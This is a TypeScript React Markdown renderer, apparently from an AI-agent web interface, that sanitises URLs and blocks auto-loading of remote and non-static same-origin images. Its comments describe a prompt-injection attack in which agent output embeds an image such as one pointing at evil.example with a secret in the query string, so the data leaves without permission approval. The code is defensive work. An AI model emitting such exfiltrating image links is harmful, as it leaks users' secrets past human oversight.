import { Fragment, memo, useState, type ComponentProps, type ReactNode } from 'react'
import ReactMarkdown, { defaultUrlTransform } from 'react-markdown'
import { ImageOff } from 'lucide-react'
import { useTranslation } from 'react-i18next'
import remarkGfm from 'remark-gfm'
import { LOCAL_SCHEME } from '@/features/files/localPaths'
import { CodeBlock } from './CodeBlock'
import { advanceSplit, EMPTY_SPLIT, type FrozenSegment, type StreamSplit } from './markdownStream'

const remarkPlugins = [remarkGfm]

function langOf(className: string | undefined): string | undefined {
  const m = /language-([\w+-]+)/.exec(className ?? '')
  return m?.[1]
}

/** 浏览器自己就能显示、不会发请求的图片：内嵌的位图 `data:image/…` 和 `blob:`。（SVG 不放行。） */
const INLINE_IMAGE = /^(?:data:image\/(?:png|jpe?g|gif|webp|avif|bmp)[;,]|blob:)/i

/**
 * react-markdown 默认会把 data: / blob: 的 src 清空；图片的这两种形式放行，其余走默认清洗（拦掉 javascript: 等）。
 * `file:` URL 和 Windows 盘符路径（`C:\…`）也留下：会话消息把它们当节点上的本地路径处理（[`LocalFiles.absolutePaths`]）。
 * 它们**从不**原样成为 `href` / `src`：没有本地路径处理时，链接显示成文字，图片由 `classifyImage` 拦掉。
 */
function urlTransform(url: string, key: string, node: { tagName?: string }): string {
  if (key === 'src' && node.tagName === 'img' && INLINE_IMAGE.test(url)) return url
  if (LOCAL_SCHEME.test(url)) return url
  return defaultUrlTransform(url)
}

export type ImageSource = { kind: 'inline' } | { kind: 'static' } | { kind: 'remote'; host: string } | { kind: 'blocked' }

/**
 * 同源也不等于安全：`![](/x?d=<秘密>)` 不用点击就会把内容送到 hub（docs/spec/web.md § 4.6 消息流），`![](/assets/<秘密>)` 把数据放进路径里也一样。
 * 所以同源图片只直接加载 hub 自己下发的静态资源，并且收得很紧：
 * - 构建产物 `/assets/<文件名>`、图标目录 `/icons/<文件名>`：**只有一层**，文件名限 `[A-Za-z0-9._-]`、至多 `STATIC_NAME_MAX` 个字符
 *   （百分号编码、子目录、`@`、`~` 之类一律不放行——它们是往路径里塞数据的口子，构建产物的文件名里都没有）；
 * - 根目录下几个固定文件名；
 * - **不能带 query**（空的 `?` 也不行），不能带用户名 / 密码。
 * 其余同源路径和远程图片一样：占位 + 点击才加载。
 */
const STATIC_PREFIXES = ['/assets/', '/icons/']
const STATIC_FILES = new Set(['/favicon.svg', '/apple-touch-icon.png', '/icon-192.png', '/icon-512.png', '/icon-maskable-512.png'])
/** 静态文件名的字符集（Vite 的产物名是 `名字-哈希.扩展名`）。 */
const STATIC_NAME = /^[A-Za-z0-9._-]+$/
/** 静态文件名的长度上限：够放任何构建产物名，又不够往里面塞一段有用的数据。 */
export const STATIC_NAME_MAX = 128

function isStaticAsset(url: URL): boolean {
  if (url.href.includes('?') || url.username !== '' || url.password !== '') return false
  // `new URL` 已经把 `/assets/../x`、`%2e%2e` 之类规范化掉了，这里看到的是最终路径
  const path = url.pathname
  if (STATIC_FILES.has(path)) return true
  const prefix = STATIC_PREFIXES.find((p) => path.startsWith(p))
  if (!prefix) return false
  const name = path.slice(prefix.length)
  return name.length > 0 && name.length <= STATIC_NAME_MAX && STATIC_NAME.test(name) && name !== '.' && name !== '..'
}

/** 判断一个 Markdown 图片地址会不会让浏览器去访问 hub 的非静态路径或外部主机。 */
export function classifyImage(src: string, origin: string = location.origin): ImageSource {
  if (!src) return { kind: 'blocked' }
  if (INLINE_IMAGE.test(src)) return { kind: 'inline' }
  let url: URL
  try {
    url = new URL(src, origin)
  } catch {
    return { kind: 'blocked' }
  }
  if (url.protocol !== 'http:' && url.protocol !== 'https:') return { kind: 'blocked' }
  if (url.origin === origin && isStaticAsset(url)) return { kind: 'static' }
  return { kind: 'remote', host: url.host }
}

/**
 * Markdown 里的图片。agent 的输出可能被 prompt 注入，`![](https://evil.example/x?d=<秘密>)` 会让浏览器立刻发请求，
 * 绕过 daemon 的权限审批把数据送出去（docs/spec/web.md § 4.6 消息流；hub 的 CSP 见 docs/spec/hub.md § 2.1 安全头）。所以远程图片只显示一个占位按钮（带主机名），点了才加载；
 * 同源图片也一样，除非是 hub 自己的静态资源（见 `isStaticAsset`）。
 */
function MarkdownImage({ src, alt }: { src: string; alt?: string }) {
  const { t } = useTranslation()
  const [state, setState] = useState<'idle' | 'loaded' | 'failed'>('idle')
  const kind = classifyImage(src)
  if (kind.kind === 'blocked') return alt ? <span className="text-fg-subtle">{alt}</span> : null
  if (state === 'failed' && kind.kind === 'remote')
    // hub 的 CSP（img-src 'self' data: blob:）会拦掉远程图片：退回成一个普通链接，由用户自己决定要不要打开
    return (
      <a href={src} target="_blank" rel="noopener noreferrer" className="my-2 inline-flex max-w-full items-center gap-2 text-sm" data-testid="md-image-link">
        <ImageOff className="size-4 shrink-0" aria-hidden />
        <span className="min-w-0 truncate">{t('markdown.openImage', { host: kind.host })}</span>
      </a>
    )
  if (kind.kind === 'inline' || kind.kind === 'static' || state === 'loaded')
    return (
      <img
        src={src}
        alt={alt ?? ''}
        loading="lazy"
        decoding="async"
        referrerPolicy="no-referrer"
        className="my-2 max-w-full rounded-md"
        onError={() => kind.kind === 'remote' && setState('failed')}
      />
    )
  return (
    <button
      type="button"
      onClick={() => setState('loaded')}
      className="my-2 inline-flex max-w-full items-center gap-2 rounded-md border border-dashed border-border-strong bg-bg-subtle px-3 py-2 text-left text-sm text-fg-muted hover:bg-bg-hover"
      data-testid="md-image-placeholder"
      data-host={kind.host}
      title={t('markdown.imageHint')}
    >
      <ImageOff className="size-4 shrink-0" aria-hidden />
      <span className="min-w-0 truncate">{t('markdown.loadImage', { host: kind.host })}</span>
      {alt ? <span className="min-w-0 truncate text-fg-subtle">· {alt}</span> : null}
    </button>
  )
}

/**
 * 渲染的是节点上的某个文件（文件浏览，docs/spec/web.md § 4.7）时，文件里的相对图片和链接指向节点上的文件，不是 hub 上的地址：
 * 交给这里的回调，经 `fs.read` 取、在应用内跳转，浏览器不会拿相对地址去发请求。
 * 会话消息（§ 4.6「本地文件链接」）也用它：agent 写的路径同样指节点上的文件，那时 `absolutePaths` 为 true。
 */
export interface LocalFiles {
  /** 本地地址 → 节点上的路径；解析不了（走出项目目录、`#锚点`、项目外的绝对路径）返回 null。 */
  resolve: (url: string) => string | null
  /** 渲染一张节点上的图片。 */
  image: (path: string, alt: string | undefined) => ReactNode
  /** 渲染一个指向节点上文件或目录的链接。 */
  link: (path: string, children: ReactNode) => ReactNode
  /**
   * 会话消息：`/` 开头的绝对路径、`file:` URL、盘符路径也是本地地址（交给 `resolve`，按节点上的项目目录找），
   * 而不是 hub 上的地址。文件浏览里不开：那里 `/x` 相对项目目录。
   */
  absolutePaths?: boolean
  /** 本地地址解析不了时链接怎么显示；不给就是普通文字。 */
  unresolved?: (url: string, children: ReactNode) => ReactNode
}

/** 有协议（`https:`、`mailto:`、`data:`…）或 `//` 开头：不是相对地址。 */
const isAbsoluteUrl = (url: string): boolean => url.startsWith('//') || /^[a-z][a-z0-9+.-]*:/i.test(url)

/** 这个地址要不要交给 [`LocalFiles`]：相对地址总是；会话消息里还有绝对路径、`file:` 和盘符路径。 */
const isLocalUrl = (local: LocalFiles, url: string): boolean => !isAbsoluteUrl(url) || (local.absolutePaths === true && LOCAL_SCHEME.test(url))

/**
 * 一段 Markdown 的渲染：整段渲染和流式分段渲染（见 `Markdown`）共用这一份，安全设置对每一段都一样。
 * 原始 HTML 不会被解释：没有用 rehype-raw，react-markdown 把 HTML 节点当作文本转义输出
 * （刻意没开 `skipHtml`——那会把 `Vec<String>` 里的 `<String>` 当成标签吞掉）。
 * react-markdown 不包外层元素，渲染出的块元素直接是 `div.md` 的子元素。
 */
const MarkdownBody = memo(function MarkdownBody({ text, streaming, local }: { text: string; streaming?: boolean; local?: LocalFiles }) {
  return (
    <ReactMarkdown
      remarkPlugins={remarkPlugins}
      urlTransform={urlTransform}
      components={{
        a: ({ node: _n, ...props }: ComponentProps<'a'> & { node?: unknown }) => {
          if (local && typeof props.href === 'string' && isLocalUrl(local, props.href)) {
            const path = local.resolve(props.href)
            if (path !== null) return local.link(path, props.children)
            return local.unresolved ? local.unresolved(props.href, props.children) : <span>{props.children}</span>
          }
          // `file:` / 盘符路径没人处理：不能变成可点的 href
          if (typeof props.href === 'string' && LOCAL_SCHEME.test(props.href)) return <span>{props.children}</span>
          return <a {...props} target="_blank" rel="noopener noreferrer" />
        },
        img: ({ node: _n, src, alt }: ComponentProps<'img'> & { node?: unknown }) => {
          if (local && typeof src === 'string' && src !== '' && isLocalUrl(local, src)) {
            const path = local.resolve(src)
            return path === null ? alt ? <span className="text-fg-subtle">{alt}</span> : null : local.image(path, alt)
          }
          return <MarkdownImage src={typeof src === 'string' ? src : ''} alt={alt} />
        },
        pre: ({ children }) => <>{children}</>,
        code: ({ className, children, node: _n, ...props }: ComponentProps<'code'> & { node?: unknown }) => {
          const lang = langOf(className)
          const raw = String(children ?? '')
          if (lang || raw.includes('\n')) return <CodeBlock code={raw.replace(/\n$/, '')} lang={lang} streaming={streaming} />
          return (
            <code className={className} {...props}>
              {children}
            </code>
          )
        },
      }}
    >
      {text}
    </ReactMarkdown>
  )
})

/**
 * `div.md` 和里面的各段。`split` 为 null 时整段一次渲染；否则封闭的段各自一个 `MarkdownBody`（key 是起点，文字不再变，
 * memo 让它只解析一次），最后是尾巴。段与段之间放一个换行文本节点：整段渲染时 remark-rehype 在顶层块之间也是一个换行，
 * 两种渲染出来的 DOM 一样。整段渲染的 key 是 0，和分段时的第一段是同一个实例（流式中途退回整段渲染时第一块不重新挂载）。
 */
export function MarkdownView({ text, split, streaming, local }: { text: string; split: StreamSplit | null; streaming?: boolean; local?: LocalFiles }) {
  const parts: readonly FrozenSegment[] =
    split === null || split.whole ? [{ start: 0, text }] : [...split.frozen, { start: split.tailStart, text: text.slice(split.tailStart) }]
  return (
    <div className={streaming ? 'md stream-caret' : 'md'}>
      {parts.map((p, i) => (
        <Fragment key={p.start}>
          {i > 0 ? '\n' : null}
          <MarkdownBody text={p.text} streaming={streaming} local={local} />
        </Fragment>
      ))}
    </div>
  )
}

/**
 * Markdown 渲染，安全设置见 `MarkdownBody`。`streaming` 为 true 时代码块不高亮、末尾带闪烁光标。`local` 见 [`LocalFiles`]：
 * 只有渲染节点上的文件时才传，绝对地址（外部链接、远程图片、`data:`）的处理和消息里完全一样。
 *
 * 流式时文字每帧都在变：按 `advanceSplit`（markdownStream.ts）切成封闭的段和尾巴，每帧只重新解析尾巴，
 * 渲染结果和同一时刻整段渲染一样。没有流式过的（历史消息、文件预览）整段一次渲染。
 *
 * 流式过的这个实例在流式结束后沿用同样的分段：换回整段渲染会让第一块之后的每一块重新挂载——节点上的图片要再取一次
 * （`LocalFiles.image` 挂载时才读）、点开的远程图片变回占位、选中的文字丢掉。分段和整段渲染出来的 DOM 一样，
 * 所以留着不换；这条消息重新挂载（滚出视口再回来、刷新）后就是整段渲染。
 */
export const Markdown = memo(function Markdown({ text, streaming, local }: { text: string; streaming?: boolean; local?: LocalFiles }) {
  const [split, setSplit] = useState<StreamSplit | null>(null)
  let current = split
  if (streaming || split !== null) {
    current = advanceSplit(split ?? EMPTY_SPLIT, text)
    // 由 props 推导的状态：渲染时更新（React 会立刻用新状态重渲染这个组件），不放到 effect 里晚一帧
    if (current !== split) setSplit(current)
  }
  return <MarkdownView text={text} split={current} streaming={streaming} local={local} />
})
